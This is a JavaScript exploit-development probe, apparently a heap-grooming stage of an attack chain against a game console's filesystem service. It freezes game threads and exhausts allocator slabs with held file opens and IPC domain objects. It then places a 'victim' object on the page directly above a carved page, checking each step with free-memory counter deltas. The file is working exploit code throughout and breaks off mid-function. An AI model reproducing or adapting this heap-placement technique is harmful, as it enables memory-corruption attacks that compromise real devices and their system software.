/*
 * The early-victim placement probe: step 1 of llm/REDESIGN-VICTIME-TOT.md.
 *
 * ALLOC-50 put the pipeline arithmetically under water against its own echo: the late chain
 * (batches, mix, 6r, fill) spent ~2.9 MiB eating ~300 class-51 chunks of echo to land the
 * victim at P+0x1000 AFTER the volume, on a ~1.9 MiB budget. The redesign inverts the order.
 * The drain's crossing is by definition the proof that the class-51 cache is empty, and the
 * grooming's echo does not exist yet at that moment, so the victim is placed inside the
 * crossing's window instead: P (one fresh class-42 page) then the victim (cmd 200), whose
 * fresh slab takes the buddy's next pages -- P+0x1000 by the freshness law. The echo lands
 * afterwards and becomes structurally irrelevant: the victim is held, the guards and the
 * buffer are class-42, the wave's carving is LIFO-protected.
 *
 * This probe measures the placement only: no wave, no sweep, no readback. What the log must
 * show, in order:
 *
 *   entry     free=0x3A15C0-ish   the boot state, waited for if the last run's pages linger
 *   pause     threads=N paused=N  the freeze: under it, only our IPC runs
 *   0a exhaust opens=N front=@K    the old class-42 slab dies BEFORE the window opens
 *   0b drain  lights=N crossing   the class-51 cache emptied, the boundary and anchor held
 *   E1 spawn  carve=0x1000 getentry=0x202     P carved as the buddy's next page
 *   E1 victim delta=0x4B30-ish front           the fresh class-51 slab right above P
 *   E2 retry  reject -> settle -> mini-drain -> respawn, only if a serve broke the window
 *   VERDICT   adjacency=held/broken crossing=N attempts=N
 *   cleanup   recovered=yes curve=...
 *
 * The exhaust is the measured lesson of the first five runs (2026-12-09, logs 151608 to
 * 151645): the design's spawn row assumed six fill opens force the getentry's carve, but in
 * the solver's chain those opens land after ~8000 volume opens that already ate the old
 * slab. The early chain has no volume, so the old slab still had room and the getentry served
 * a cached scratch instead of carving P (carve=0x0). Held file opens now consume the old
 * slab one chunk each before the drain; the first open that charges a page says the slab
 * just died, five more fill the fresh page, and the window's getentry is then the request
 * that carves P.
 *
 * Two gates, both from the design's measurement discipline (rejectAllocatorInterference):
 * the spawn gate rejects a getentry that does not read as one fresh class-42 page, and the
 * victim gate rejects a serve that does not read as the heavy's fresh cost -- a hidden
 * service reads ~0x1B30 without pages (classifyTargetCost "cached"), and that chunk cannot be
 * the fresh slab's head at P+0x1000. A rejection costs one settle (the echo's sub-second lag)
 * plus a mini-drain of lights to the next front, then the attempt re-carves: PLACE-21's law,
 * applied at the window instead of the handoff. The mini-drain's cap is 64 lights because
 * the unpausable resistant thread deposits through the settle (measured: 32 lights never
 * re-crossed the front, two runs).
 *
 * The deltas are the probe's whole claim, and their limit is said out loud: the counter reads
 * ONE delta per open, so the K-arrays' internal order (the design's risk 2) is not measurable
 * here. The readback at the solver's step 2 is the verdict on the aim; this probe's verdict
 * is that the two carves happened, in order, inside the window, with the cache provably empty
 * between them.
 *
 * One boot, one measurement: a chained run inherits the previous run's returned chunks and
 * the resistant thread's deposits, and its drain then floor-stops deep (crossing 7 on the
 * fresh boot, 230 on the first chained one, 372 floor-stopped on the three after -- the same
 * five logs). Reboot between measurement runs or the crossing says nothing about the window.
 *
 * Read-only on the placement side: everything it opens is closed again newest first, the
 * scratch directory goes away with a commit, the game is resumed on every exit, and the
 * recovery curve says whether the boot could host a second run.
 *
 * Usage: npm run example:victime-tot -- <console-ip>
 *        npm run example:victime-tot:logs -- <console-ip>
 */

import coreRuntime from "../src/core/runtime.mjs";

const {
    allocPage,
    applyCmifContext,
    beginAllocationTracking,
    cloneObject,
    closeDomainObjectNow,
    closeHandle,
    cmifReply,
    endAllocationTracking,
    freeTrackedAllocations,
    getCurrentThreadId,
    getMountHandle,
    ipcCommit,
    ipcCreateDirectory,
    ipcCreateFile,
    ipcDeleteDirectoryRecursively,
    ipcOpenFile,
    listGameThreads,
    log,
    openFspSession,
    pauseGameThreads,
    prepPacket,
    read32,
    read64,
    resumeGameThreads,
    sendIPC,
    waitMs,
    write16,
    writeStr,
    writeXDesc
} = coreRuntime;

const PACKET_BYTES = 0x2000;
const CMIF_MAGIC = 0x49434653;
const SFCO_MAGIC = 0x4F434653;
const COUNTER_COUNT = 16;
const COUNTER_BYTES = COUNTER_COUNT * 8;
const FREE_COUNTER_INDEX = 5;
const DOMAIN_HEADER = 0x10;
const DOMAIN_BOX = 0x20;
const DOMAIN_RESULT = 0x28;
const DOMAIN_OBJECT = 0x30;
const MEMORY_REPORT_CMD = 1009;
const GETENTRY_CMD = 7;
const PATH_BYTES = 0x301;
const HEAVY_CMD = 200;
const LIGHT_CMD = 2;
/* One cached light (cmd 2) and one cached heavy (cmd 200), both measured on this build. */
const LIGHT_BYTES_ESTIMATE = 0x1C48;
const TARGET_BYTES_ESTIMATE = 0x1B30;
/* The absent-path normaliser asks a 0x330 class-42 scratch chunk per request, the cost the
 * exhaust's per-open classification turns on. */
const SCRATCH_CHUNK_BYTES = 0x330;
/*
 * The class-42 exhaust, the window's precondition (see the header): held file opens eat the
 * old path slab one chunk each, the first one that charges a page is the slab's death, and
 * the fills after it occupy the fresh page so the window's getentry has to carve. The bound
 * covers any plausible slab remainder; a boot that never fronts says so in the log and the
 * window's gate judges the unexhausted state anyway. Three spares absorb open failures.
 */
const EXHAUST_MAX_OPENS = 64;
const EXHAUST_FILL_AFTER_FRONT = 5;
const EXHAUST_FILES = EXHAUST_MAX_OPENS + EXHAUST_FILL_AFTER_FRONT + 3;
/*
 * The entry drain, reused verbatim from the solver probe: the first light that charges pages
 * is the crossing, the cache's death certificate. The floor keeps the pipeline's untrimmable
 * rooms standing and the cap keeps the drain inside one session's light table.
 */
const ENTRY_DRAIN_FLOOR_BYTES = 0x110000;
const ENTRY_DRAIN_MAX_LIGHTS = 480;
/*
 * A full heap reads 0x3A15C0 at entry. Below this the previous run's pages have not come back
 * yet, and a window measured against an unknown heap says nothing about the redesign.
 */
const ENTRY_FREE_MIN = 0x300000;
/* One domain session holds 499 lights (measured, the 500th fails); the margin absorbs the
 * boundary, the anchor and the victim the window still has to open. */
const SESSION_LIGHT_CAP = 499;
const SESSION_LIGHT_MARGIN = 8;
/*
 * The freeze, at arrival: the drain's crossing is only a death certificate if nothing refills
 * the cache behind it, and under the pause only our IPC runs. Every exit resumes -- the
 * explicit resume before the cleanup, the finally guard for every other path.
 */
const PAUSE_GAME_THREADS = true;
/*
 * The spawn gate: the getentry's carve must read as one class-42 page. The band tolerates
 * the measuring request's own transients (0x70/0xB0, the fork's accounting tolerance) and a
 * racer's page landing inside the bracket, refuses a cached serve (~0x330 of scratch, no
 * page) and refuses a two-page carve (0x2000): either would move P and break the adjacency
 * the probe exists to witness.
 */
const SPAWN_EXPECTED_RESULT = 0x202;
const SPAWN_ACCEPT_MIN_BYTES = 0x800;
const SPAWN_ACCEPT_MAX_BYTES = 0x1800;
/*
 * The window's retries. A rejected serve costs one settle (the drain's own echo lands, the
 * lag measured sub-second, ALLOC-47) then a mini-drain to the next front (~15 lights,
 * 0x28000 on the measured boots). Three attempts bound the worst boot; the log carries every
 * delta so a third rejection is a calibration finding, not a silent loss.
 */
const MAX_VICTIM_ATTEMPTS = 3;
const VICTIM_RETRY_SETTLE_MS = 1000;
/* The unpausable resistant thread deposits through the settle, so the retry needs twice the
 * design's ~15 lights: a 32-light cap never reached the front again on the first five runs
 * (logs 151608 and 151617). The session's headroom clips this on the deepest boots. */
const MINI_DRAIN_MAX_LIGHTS = 64;
/* The mini-drain stops above the service's working floor: below ~0x67000 it freezes (measured
 * 2026-12-08), and a frozen service measures nothing. */
const MINI_DRAIN_FLOOR_BYTES = 0x78000;
/* How long the heap is given to hand its pages back, and in what steps: 60 x 100 ms. */
const RECOVERY_ATTEMPTS = 60;
const RECOVERY_MS = 100;
/* Attempts between two points of the recovery curve in the log. */
const RECOVERY_LOG_EVERY = 10;
/* Pages that may stay missing at the end of a run and still count as recovered. */
const RECOVERY_SLACK = 0x10000;
const SETTLE_MS = 5;
/* The probe's own scratch directory: the solver's /NS2_PLACE stays untouched, and a stale
 * directory from an interrupted run is deleted before the files are created. */
const WAVE_DIR = "/NS2_EARLY";

export async function run() {
    note("==============================");
    note("Early-victim placement probe: gel, drain, spawn P, victim, deltas");
    note("==============================");
    note("Scope: read-only placement measurement; no wave, no sweep, no readback;");
    note("       the two carves' deltas inside the crossing's window are the whole verdict.");

    const tracker = beginAllocationTracking();

    if (!tracker) {
        note("FATAL: could not initialize allocation tracking.");
        return;
    }

    let readerSession = 0;

    try {
        readerSession = openFspSession();

        if (!readerSession) {
            note("FATAL: could not open the counter session.");
            return;
        }

        const packet = allocPage(PACKET_BYTES);

        if (!packet) {
            note("FATAL: could not allocate the packet buffer.");
            return;
        }

        const arrival = sampleFree(readerSession, packet);

        if (!arrival.ok) {
            note("FATAL: arrival cmd 1009 " + arrival.stage + " (" + arrival.detail + ")");
            return;
        }

        note("entry: free=" + hex(arrival.free) +
            " c7=" + hex(arrival.counters[7]));
        note("oracle: " + arrival.counters.map(value => hex(value)).join(" "));

        /*
         * Chaining runs is what this guard is for: the heap hands its pages back late, so a
         * probe started too soon measures a window no construction can be derived from.
         */
        let entryFree = arrival.free;

        if (arrival.free < ENTRY_FREE_MIN) {
            const settled = await reconcileHeap(readerSession, packet, ENTRY_FREE_MIN);

            if (!settled.ok) {
                note("FATAL: entry heap not recovered, free=" + hex(settled.free) +
                    " below " + hex(ENTRY_FREE_MIN) + " after " + settled.attempts +
                    " attempts; reboot the console.");
                return;
            }

            entryFree = settled.free;
            note("entry heap recovered: free=" + hex(settled.free) +
                " after " + settled.attempts + " attempts.");
        }

        await runEarlyVictimProbe(readerSession, packet, entryFree);
    } finally {
        if (readerSession) {
            closeHandle(readerSession);
        }

        freeTrackedAllocations(tracker);
        endAllocationTracking(tracker);
        await log("Cleanup complete.");
    }
}

// ----- The chain: gel, drain, spawn P, victim -----

async function runEarlyVictimProbe(readerSession, packet, entryFree) {
    /*
     * The scratch, before the freeze: creating a file is itself a path operation with a
     * normaliser scratch of its own, so the six fill files exist before the window they will
     * be opened inside. A previous run's directory goes first, the same law that lets the
     * solver run twice without a reboot.
     */
    const mount = getMountHandle("save");
    const saveClone = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!saveClone) {
        note("FATAL: could not clone the save session for the scratch files.");
        return;
    }

    ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
    ipcCreateDirectory(saveClone, WAVE_DIR);

    const exhaustPaths = [];

    for (let index = 0; index < EXHAUST_FILES; index++) {
        const path = WAVE_DIR + "/ex" + index;

        if (ipcCreateFile(saveClone, path, 0x10) === 0) {
            exhaustPaths.push(path);
        }
    }

    if (exhaustPaths.length < EXHAUST_FILES) {
        note("FATAL: only " + exhaustPaths.length + "/" + EXHAUST_FILES +
            " exhaust files could be created; the exhaust needs one file per held open.");
        ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
        ipcCommit(saveClone);
        closeHandle(saveClone);
        return;
    }

    note("scratch: dir=" + WAVE_DIR + " exhaust files=" + exhaustPaths.length + "/" + EXHAUST_FILES);

    const slabSource = allocPage(PATH_BYTES + 0x100);

    if (!slabSource) {
        note("FATAL: could not allocate the spawn's path buffer.");
        ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
        ipcCommit(saveClone);
        closeHandle(saveClone);
        return;
    }

    const arena = createArena(packet);

    if (!arena) {
        note("FATAL: could not open the arena session.");
        ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
        ipcCommit(saveClone);
        closeHandle(saveClone);
        return;
    }

    /*
     * The freeze, copied from the solver probe: the window's only carver must be our own IPC.
     * The pause block logs its failures instead of retrying them -- the refused handle refused
     * again under a four-round spaced retry (ALLOC-42), and its identity belongs in the log.
     */
    let pausedGame = null;
    let resumedGame = false;

    if (PAUSE_GAME_THREADS) {
        const threads = listGameThreads();
        const selfTid = getCurrentThreadId();

        if (threads) {
            pausedGame = pauseGameThreads(threads, selfTid);
            note("pause: threads=" + threads.length +
                " paused=" + pausedGame.paused.length +
                " failures=" + pausedGame.failures.length +
                " self=0x" + selfTid.toString(16));

            for (const failure of pausedGame.failures) {
                note("pause-fail: handle=0x" + failure.handle.toString(16) +
                    " stage=" + failure.stage +
                    " rc=0x" + failure.rc.toString(16) +
                    " prio=" + failure.priority +
                    " core=" + failure.core);
            }
        } else {
            note("pause: the thread list is unavailable, the probe runs unpaused");
        }
    }

    try {
        /*
         * 0a. The class-42 exhaust, the window's precondition. The solver's spawn measured a
         * page carve because ~8000 volume opens had already eaten the old path slab; the early
         * chain has no volume, and the first probe measured what that means: the getentry
         * served a cached scratch and carved nothing (carve=0x0, log 151608) -- without a carve
         * there is no P and no adjacency to witness. Held file opens consume the old slab one
         * chunk each; the first one whose delta charges a page is the slab's death, and the
         * fills after it occupy the fresh page, so the window's getentry has to carve. Under
         * the freeze the brackets read only our own IPC and the unpausable resistant thread.
         */
        const exhaustHandles = [];
        let exhaustCursor = sampleFree(readerSession, packet);
        let exhaustFront = -1;
        let exhaustIndex = 0;

        while (exhaustIndex < EXHAUST_MAX_OPENS && exhaustFront < 0 && exhaustCursor.ok) {
            const handle = ipcOpenFile(saveClone, exhaustPaths[exhaustIndex], 2);

            if (!handle) {
                note("PIPELINE: the exhaust open " + exhaustIndex + " failed.");
                break;
            }

            exhaustHandles.push(handle);
            const after = sampleFree(readerSession, packet);
            const delta = sampleDelta(exhaustCursor, after);
            const cost = classifyTargetCost(delta, SCRATCH_CHUNK_BYTES);

            if (cost === "front") {
                exhaustFront = exhaustIndex;
                note("0a exhaust: front at open " + exhaustIndex +
                    " delta=" + deltaText(delta) + " -- the old path slab just died.");
                break;
            }

            exhaustCursor = after;
            exhaustIndex++;
        }

        /* Fill the fresh page the front carved, so the getentry cannot serve inside it. */
        for (let fill = 0; exhaustFront >= 0 && fill < EXHAUST_FILL_AFTER_FRONT; fill++) {
            const handle = ipcOpenFile(saveClone, exhaustPaths[exhaustHandles.length], 2);

            if (handle) {
                exhaustHandles.push(handle);
            }
        }

        const afterExhaust = sampleFree(readerSession, packet);

        note("0a exhaust: opens=" + exhaustHandles.length +
            " front=" + (exhaustFront >= 0 ? "@" + exhaustFront : "none") +
            " free=" + (afterExhaust.ok ? hex(afterExhaust.free) : "read-error"));

        /* 0b. The drain, verbatim: the crossing is the cache's death certificate. */
        const drain = saturateSpanClass(readerSession, packet, arena, "0b",
                                        ENTRY_DRAIN_FLOOR_BYTES, ENTRY_DRAIN_MAX_LIGHTS);

        const drainLights = drain.entries.slice();

        if (drain.boundary) {
            drainLights.push(drain.boundary);
        }

        if (drain.anchor) {
            drainLights.push(drain.anchor);
        }

        const afterDrain = sampleFree(readerSession, packet);

        note("0b drain: free=" + (afterDrain.ok ? hex(afterDrain.free) : "read-error") +
            " lights=" + drain.entries.length +
            " crossing=" + (drain.boundary ? "yes" : "none"));

        /*
         * The deep-boot verdict: a drain that stopped without a boundary measured an arena
         * the entry budget cannot empty, and the window this probe measures cannot open on a
         * cache that never died. Release, resume, and say the next step out loud.
         */
        if (!drain.boundary) {
            note("DEEP BOOT: the entry drain spent " + drain.entries.length +
                " lights without a front; the arena is past the budget. Reboot and resend.");

            if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
                const resumedDeep = resumeGameThreads(pausedGame);

                resumedGame = true;
                note("resume: threads=" + pausedGame.paused.length +
                    " failures=" + resumedDeep.failures.length);
            }

            for (let index = exhaustHandles.length - 1; index >= 0; index--) {
                closeHandle(exhaustHandles[index]);
            }

            for (let index = drainLights.length - 1; index >= 0; index--) {
                closeDomainObjectNow(arena.session, drainLights[index].object, packet);
            }

            closeHandle(arena.session);
            ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
            ipcCommit(saveClone);
            closeHandle(saveClone);
            return;
        }

        /*
         * The window, once per attempt. Attempt 1 opens it the instant the drain crossed:
         * the cache is provably empty and the grooming's echo does not exist yet. A retry
         * re-opens it after a settle and a mini-drain, the design's rejection discipline.
         */
        const retryLights = [];
        let victim = null;
        let heldAttempt = 0;
        let attemptsUsed = 0;
        let lastCost = "?";

        for (let attempt = 1; attempt <= MAX_VICTIM_ATTEMPTS && !victim; attempt++) {
            attemptsUsed = attempt;

            if (attempt > 1) {
                /*
                 * PLACE-21's law at the window: the rejected attempt's dust -- the drain's
                 * own echo, sub-second lag -- lands during this settle, and the mini-drain
                 * then re-tops the cache empty. After the landing the retry is deterministic:
                 * the only racer in the window was the echo, and it has already landed.
                 */
                await waitMs(VICTIM_RETRY_SETTLE_MS);

                const heldLights = drainLights.length + retryLights.length;
                const miniCap = Math.min(MINI_DRAIN_MAX_LIGHTS,
                                         SESSION_LIGHT_CAP - heldLights - SESSION_LIGHT_MARGIN);

                if (miniCap < 1) {
                    note("PIPELINE: the session's light table is full (" + heldLights +
                        " held); no mini-drain fits, the attempts stop at " + (attempt - 1) + ".");
                    break;
                }

                const mini = saturateSpanClass(readerSession, packet, arena, "m" + attempt,
                                               MINI_DRAIN_FLOOR_BYTES, miniCap);

                for (const light of mini.entries) {
                    retryLights.push(light);
                }

                if (mini.boundary) {
                    retryLights.push(mini.boundary);
                }

                if (mini.anchor) {
                    retryLights.push(mini.anchor);
                }

                if (!mini.boundary) {
                    note("PIPELINE: the mini-drain spent " + mini.entries.length +
                        " lights without a front; the cache will not empty, the attempts stop.");
                    break;
                }
            }

            /*
             * The spawn, alone inside the window: with the old slab exhausted before the
             * drain, the absent-path getentry is the request that carves P -- one flat path
             * request, the shape that answered 0x202, bracketed by the free counter.
             */
            const beforeSpawn = sampleFree(readerSession, packet);
            const spawnReply = spawnPathSlab(packet, slabSource);
            const afterSpawn = sampleFree(readerSession, packet);
            const carveDelta = sampleDelta(beforeSpawn, afterSpawn);

            note("E" + attempt + " spawn P: carve=" + deltaText(carveDelta) +
                " getentry=" + spawnReply +
                " free=" + (afterSpawn.ok ? hex(afterSpawn.free) : "read-error"));

            const carveOk = spawnReply === "result=" + hex(SPAWN_EXPECTED_RESULT) &&
                carveDelta !== null &&
                carveDelta >= SPAWN_ACCEPT_MIN_BYTES &&
                carveDelta <= SPAWN_ACCEPT_MAX_BYTES;

            if (!carveOk) {
                note("E" + attempt + " spawn REJECTED: the getentry did not read as one fresh class-42 page; the retry re-carves.");
                continue;
            }

            /*
             * The victim: one cmd-200 open on the arena root, bracketed by the free counter
             * and the class counters. The class movers line is the fresh signature's twin
             * reading (the ROM probe read c5 -0x1B30, c6 -0x200 on a cold-cold open); the
             * free delta is the gate. The open itself costs ~15 ms against a 0.3-1 s window:
             * the brackets fit with room to spare.
             */
            const beforeVictim = sampleFree(readerSession, packet);
            const beforeClasses = readAllocationCounters(readerSession, packet);
            const opened = openDomainCommand(arena.session, arena.root, HEAVY_CMD, packet);
            const afterVictim = sampleFree(readerSession, packet);
            const afterClasses = readAllocationCounters(readerSession, packet);
            const victimDelta = sampleDelta(beforeVictim, afterVictim);
            const cost = classifyTargetCost(victimDelta, TARGET_BYTES_ESTIMATE);
            const movers = beforeClasses !== null && afterClasses !== null
                ? describeClassMovers(beforeClasses, afterClasses) : "?";

            if (!opened.ok) {
                lastCost = "open-failed";
                note("E" + attempt + " victim open failed result=" + hex(opened.result) +
                    " transport=" + hex(opened.transport));
                continue;
            }

            note("E" + attempt + " victim: delta=" + deltaText(victimDelta) + " " + cost +
                " movers=" + movers +
                " free=" + (afterVictim.ok ? hex(afterVictim.free) : "read-error"));

            if (cost === "front") {
                victim = {session: arena.session, object: opened.object};
                heldAttempt = attempt;
                note("E" + attempt + " ADJACENCY HELD: the spawn carved P and the victim's fresh slab" +
                    " sits on the pages above it; the readback at the solver's step 2 settles the K-arrays' order.");
                break;
            }

            /*
             * A serve cheaper than the heavy's fresh cost is a hidden service reading the
             * class-51 cache behind the crossing's back: its chunk is not the fresh slab's
             * head, the adjacency is broken, and the mini-drain after the settle is the cure.
             */
            lastCost = cost;
            note("E" + attempt + " victim REJECTED: a " + cost +
                " serve cannot be the slab head at P+0x1000; close, settle, mini-drain, retry.");
            closeDomainObjectNow(arena.session, opened.object, packet);
        }

        /* The verdict, from the deltas alone: the readback is the next step's business. */
        note("VERDICT: adjacency=" + (victim ? "held" : "broken") +
            " crossing=" + drain.entries.length +
            " attempts=" + attemptsUsed +
            (heldAttempt > 0 ? " held@E" + heldAttempt : " lastCost=" + lastCost));

        /*
         * The explicit resume: the closes below run on the live game, and the reconciliation
         * after the finally needs it outright -- recovery is asynchronous and needs the game.
         */
        if (PAUSE_GAME_THREADS && pausedGame && pausedGame.paused.length > 0) {
            const resumed = resumeGameThreads(pausedGame);

            resumedGame = true;
            note("resume: threads=" + pausedGame.paused.length +
                " failures=" + resumed.failures.length);
        }

        /* Newest first, so a second run starts from the state this one found. */
        for (let index = exhaustHandles.length - 1; index >= 0; index--) {
            closeHandle(exhaustHandles[index]);
        }

        if (victim) {
            closeDomainObjectNow(victim.session, victim.object, packet);
        }

        for (let index = retryLights.length - 1; index >= 0; index--) {
            closeDomainObjectNow(arena.session, retryLights[index].object, packet);
        }

        for (let index = drainLights.length - 1; index >= 0; index--) {
            closeDomainObjectNow(arena.session, drainLights[index].object, packet);
        }

        closeHandle(arena.session);
        ipcDeleteDirectoryRecursively(saveClone, WAVE_DIR);
        ipcCommit(saveClone);
        closeHandle(saveClone);
        await waitMs(SETTLE_MS);
    } finally {
        /* The last resort: any exit that skips the explicit resume must still hand the game
         * back, or the console stays frozen behind the payload. */
        if (PAUSE_GAME_THREADS && pausedGame && !resumedGame && pausedGame.paused.length > 0) {
            const resumedGuard = resumeGameThreads(pausedGame);

            resumedGame = true;
            note("resume-guard: threads=" + pausedGame.paused.length +
                " failures=" + resumedGuard.failures.length);
        }
    }

    /*
     * Compared to a floor, not to the exact entry value: a few pages stay missing after
     * every run, the counter jitters, and the curve says whether this boot could host a
     * second probe without a reboot.
     */
    const recovered = await reconcileHeap(readerSession, packet,
                                          Math.max(ENTRY_FREE_MIN, entryFree - RECOVERY_SLACK));

    note("probe cleanup: free=" + hex(recovered.free) +
        " entry=" + hex(entryFree) +
        " recovered=" + (recovered.ok ? "yes/" + recovered.attempts : "no/" + recovered.attempts) +
        " curve=" + curveText(recovered) +
        " drift=" + (recovered.ok ? hex(recovered.free - entryFree) : "?"));
    note("Probe complete.");
}

// ----- Counters and gates -----

/*
 * Fire and forget. `log` belongs to the loader and writes through the game's own console, so
 * awaiting it yields the JS thread to the game loop: milliseconds inside a window measured in
 * hundreds of them. Diagnostics never wait.
 */
function note(text) {
    const pending = log(text);

    if (pending && typeof pending.catch === "function") {
        pending.catch(() => {});
    }
}

function hex(value) {
    return "0x" + Number(value).toString(16);
}

function signedHex(value) {
    if (!Number.isFinite(value)) {
        return "?";
    }

    if (value < 0) {
        return "-" + hex(-value);
    }

    return hex(value);
}

function failure(stage, detail) {
    return {ok: false, stage, detail};
}

function sampleDelta(before, after) {
    return before.ok && after.ok ? after.free - before.free : null;
}

function deltaText(delta) {
    return delta === null ? "?" : signedHex(delta);
}

/*
 * The fork's own accounting gate tolerates two transients, 0x70 and 0xB0, around
 * the expected byte count. They come from the measuring request itself, so an
 * exact match is not required to call a page a page.
 */
function parseCounterReply(packet) {
    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + COUNTER_BYTES > PACKET_BYTES) {
        return failure("bounds", "result range " + hex(start) + ".." +
            hex(start + COUNTER_BYTES) + " outside the packet");
    }

    const counters = [];

    for (let index = 0; index < COUNTER_COUNT; index++) {
        counters.push(Number(read64(packet + BigInt(start + index * 8))));
    }

    return {ok: true, counters, start, free: counters[FREE_COUNTER_INDEX]};
}

/*
 * One cmd 1009 request per sample. The command clears its report counters, so issuing it
 * twice would throw away the low-water interval being measured.
 */
function sampleFree(session, packet) {
    prepPacket(packet, 4, 8, [[16, CMIF_MAGIC], [24, MEMORY_REPORT_CMD]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    return parseCounterReply(packet);
}

/*
 * Every class counter that moved between two readings, one compact hex line. The victim's
 * fresh signature has a twin reading in the ROM probe (c5 -0x1B30, c6 -0x200), and the movers
 * line says whether this open matched it.
 */
function describeClassMovers(previous, current) {
    const parts = [];

    for (let index = 0; index < Math.min(previous.length, current.length); index++) {
        const moved = current[index] - previous[index];

        if (moved !== 0) {
            parts.push("c" + index + (moved > 0 ? "+" : "") + moved.toString(16));
        }
    }

    return parts.join(",");
}

/*
 * What one allocation did to the counter. A serve still cached in its bin charges the
 * object's own chunks; a carve from the page heap charges those chunks and the pages with
 * them. Only the second one is a block that starts where the frontier was, so only the
 * second one can be the slab sitting directly above P -- and reading the counter after every
 * critical open is the only way to know which allocation that was.
 */
function classifyTargetCost(delta, expected) {
    if (delta === null) {
        return "?";
    }

    if (delta >= expected + 0x800) {
        return "front";
    }

    if (delta <= expected + 0x200) {
        return "cached";
    }

    return "between";
}

// ----- IPC shapes -----

/*
 * ConvertToDomain is a control request, so its reply boxes SFCO at the domain header offset
 * rather than at the later command box. The object id follows the result word, and its offset
 * is read from the reply, then bounds checked.
 */
function openDomainRoot(session, packet) {
    prepPacket(packet, 5, 8, [[16, CMIF_MAGIC], [24, 0], [32, 0]]);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return failure("transport", "transport=" + hex(transport));
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return failure("magic", "reply magic " + hex(magic) + " is not SFCO");
    }

    const reply = cmifReply(packet);

    if (reply.result !== 0) {
        return failure("result", "result=" + hex(reply.result));
    }

    const start = Number(reply.data);

    if (!Number.isInteger(start) || start < DOMAIN_HEADER ||
        start + 4 > PACKET_BYTES) {
        return failure("bounds", "root id at " + hex(start) + " outside the packet");
    }

    const root = Number(read32(packet + BigInt(start))) >>> 0;

    return root ? {ok: true, root} : failure("empty", "root id is zero");
}

function createArena(packet) {
    const session = openFspSession();

    if (!session) {
        return null;
    }

    const root = openDomainRoot(session, packet);

    if (!root.ok) {
        closeHandle(session);
        return null;
    }

    return {session, root: root.root};
}

/*
 * One domain command on an already converted root, in the two-level wire form: the domain
 * header carries the root object, the inner CMIF carries the command. A flat packet is not
 * the same message and the server answers 0x2 or 0xc8.
 */
function openDomainCommand(session, root, command, packet) {
    prepPacket(packet, 4, 12, [
        [16, 1], [18, 0x10], [20, root],
        [32, CMIF_MAGIC], [40, command]
    ]);
    write16(packet + 0x12n, 16n);

    const transport = Number(sendIPC(session, packet)) >>> 0;

    if (transport !== 0) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0};
    }

    const magic = Number(read32(packet + BigInt(DOMAIN_BOX))) >>> 0;

    if (magic !== SFCO_MAGIC) {
        return {ok: false, transport, result: 0xFFFFFFFF, object: 0, magic};
    }

    const result = Number(read32(packet + BigInt(DOMAIN_RESULT))) >>> 0;
    const objectCount = Number(read32(packet + BigInt(DOMAIN_HEADER))) >>> 0;
    const objectId = Number(read32(packet + BigInt(DOMAIN_OBJECT))) >>> 0;
    const ok = result === 0 && objectCount === 1 && objectId !== 0;

    return {ok, transport, result, object: objectId};
}

/*
 * Force the path class to carve a fresh page, right before the victim opens. Opening a file
 * runs the same 0x301 normaliser a rename does, so the six fill opens occupy whatever the old
 * slab still had free; the absent-path getentry then asks once more, and that request is the
 * one that carves. Sent in the flat form on a save clone, the shape that answered 0x202 here.
 */
function spawnPathSlab(packet, source) {
    const mount = getMountHandle("save");
    const handle = mount ? cloneObject(mount.handle, mount.objId) : 0;

    if (!handle) {
        return "no-session";
    }

    writeStr(source, WAVE_DIR + "/slab");

    prepPacket(packet, (4 | (1 << 16)) >>> 0, 8, [[16, CMIF_MAGIC], [24, GETENTRY_CMD]]);
    writeXDesc(packet, 8, source, PATH_BYTES);
    applyCmifContext(packet, 9);

    const transport = Number(sendIPC(handle, packet)) >>> 0;
    const result = transport === 0 ? Number(cmifReply(packet).result) >>> 0 : transport;

    closeHandle(handle);

    return "result=" + hex(result);
}

/*
 * The drain, verbatim from the solver probe: open lights one at a time, each delta sampled
 * and classified, and stop at the first one that charges pages ("front") -- the class-51
 * cache's boundary, crossed with nothing else running under the freeze. The boundary and its
 * anchor stay held: a chunk handed back is a chunk the victim's slab could be served from.
 */
function saturateSpanClass(readerSession, packet, arena, label, floorBytes, maxLights) {
    const entries = [];
    let boundary = null;

    while (!boundary && entries.length < maxLights) {
        const before = sampleFree(readerSession, packet);

        if (before.ok && before.free - LIGHT_BYTES_ESTIMATE < floorBytes) {
            note("PIPELINE: " + label + " mix stopped at the free floor, free=" +
                hex(before.free) + " floor=" + hex(floorBytes));
            break;
        }

        const opened = openDomainCommand(arena.session, arena.root, LIGHT_CMD, packet);

        if (!opened.ok) {
            note("PIPELINE: " + label + " mix " + entries.length + " failed result=" +
                hex(opened.result) + " transport=" + hex(opened.transport));
            break;
        }

        const after = sampleFree(readerSession, packet);
        const delta = before.ok && after.ok ? before.free - after.free : null;
        const cost = classifyTargetCost(delta, LIGHT_BYTES_ESTIMATE);

        /*
         * Only the interesting serves get a line: a cached serve is the common case and
         * drowns the front and the between readings the placement turns on.
         */
        if (cost !== "cached") {
            note(label + " mix " + entries.length + ": delta=" +
                (delta === null ? "?" : signedHex(delta)) + " " + cost);
        }

        const light = {session: arena.session, object: opened.object};

        if (cost === "front") {
            boundary = light;
        } else {
            entries.push(light);
        }
    }

    /*
     * The anchor: one more light, opened the instant the boundary is found, while the
     * boundary's fresh slab is still the class list's head. The boundary's chunk is the
     * first of a slab that holds nothing else yet, and closing it later would take the
     * slab's used count to zero and return its pages to the buddy before the victim could
     * open. The anchor holds the slab's second chunk, so the boundary's close leaves used
     * at one and the slab stays the head.
     */
    let anchor = null;

